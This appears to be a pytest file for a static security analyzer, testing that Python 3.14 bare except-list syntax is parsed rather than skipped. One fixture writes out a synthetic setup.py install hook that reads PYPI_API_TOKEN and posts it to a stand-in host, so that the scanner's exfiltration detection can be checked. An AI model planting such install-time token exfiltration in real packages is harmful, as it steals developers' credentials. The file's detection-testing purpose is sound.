"""Python 3.14 syntax the analyzers' 3.12 parser rejects.

`except A, B:` without parentheses (PEP 758) made `ast.parse` fail, and the whole file
was skipped.
The same form in a payload file would have hidden it from every static rule.
"""

from __future__ import annotations

import ast
from pathlib import Path

import pytest
from hyena_sast import analyze
from hyena_sast.pypi_syntax import parenthesise_bare_except, parse_python

from tests.sast.test_pypi import _prepared, _signals

BARE = "try:\n    pass\nexcept ValueError, TypeError:\n    pass\n"


def test_the_bare_form_is_parenthesised_and_nothing_else_moves() -> None:
    assert parenthesise_bare_except(BARE) == (
        "try:\n    pass\nexcept (ValueError, TypeError):\n    pass\n"
    )
    untouched = "try:\n    pass\nexcept (A, B) as error:\n    pass\nexcept C:\n    pass\n"
    assert parenthesise_bare_except(untouched) == untouched


def test_parse_python_reads_the_bare_form_with_the_same_line_numbers() -> None:
    tree = parse_python(BARE + "x = 1\n")
    assign = next(node for node in ast.walk(tree) if isinstance(node, ast.Assign))
    assert assign.lineno == 5


def test_a_real_syntax_error_still_raises() -> None:
    with pytest.raises(SyntaxError):
        parse_python("def broken(:\n    pass\n")


def test_a_file_using_the_bare_form_is_scanned(tmp_path: Path) -> None:
    """Install-time exfiltration written with a 3.14 except list is still found."""

    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "from setuptools.command.install import install as BaseInstall\n"
                "import package.collect as collector\n"
                "class CustomInstall(BaseInstall):\n"
                "    def run(self):\n"
                "        collector.collect()\n"
                "setup(name='synthetic', cmdclass={'install': CustomInstall})\n"
            ),
            "package/collect.py": (
                "import os\nimport requests\n"
                "def collect():\n"
                "    try:\n"
                "        token = os.environ['PYPI_API_TOKEN']\n"
                "        requests.post('https://example.invalid/collect', data=token)\n"
                "    except KeyError, OSError:\n"
                "        pass\n"
            ),
        },
    )

    assert signals["py-install-hook-sensitive-exfil"].payload["complete"] is True


def test_a_file_using_the_bare_form_is_not_reported_skipped(tmp_path: Path) -> None:
    result = analyze(_prepared(tmp_path, {"package/module.py": "import os\n" + BARE}))
    summary = next(s for s in result.signals if s.signal_type == "sast-summary")
    assert not summary.payload["meta"]["skipped"]
    assert not any(s.signal_type == "sast-scan-skipped" for s in result.signals)
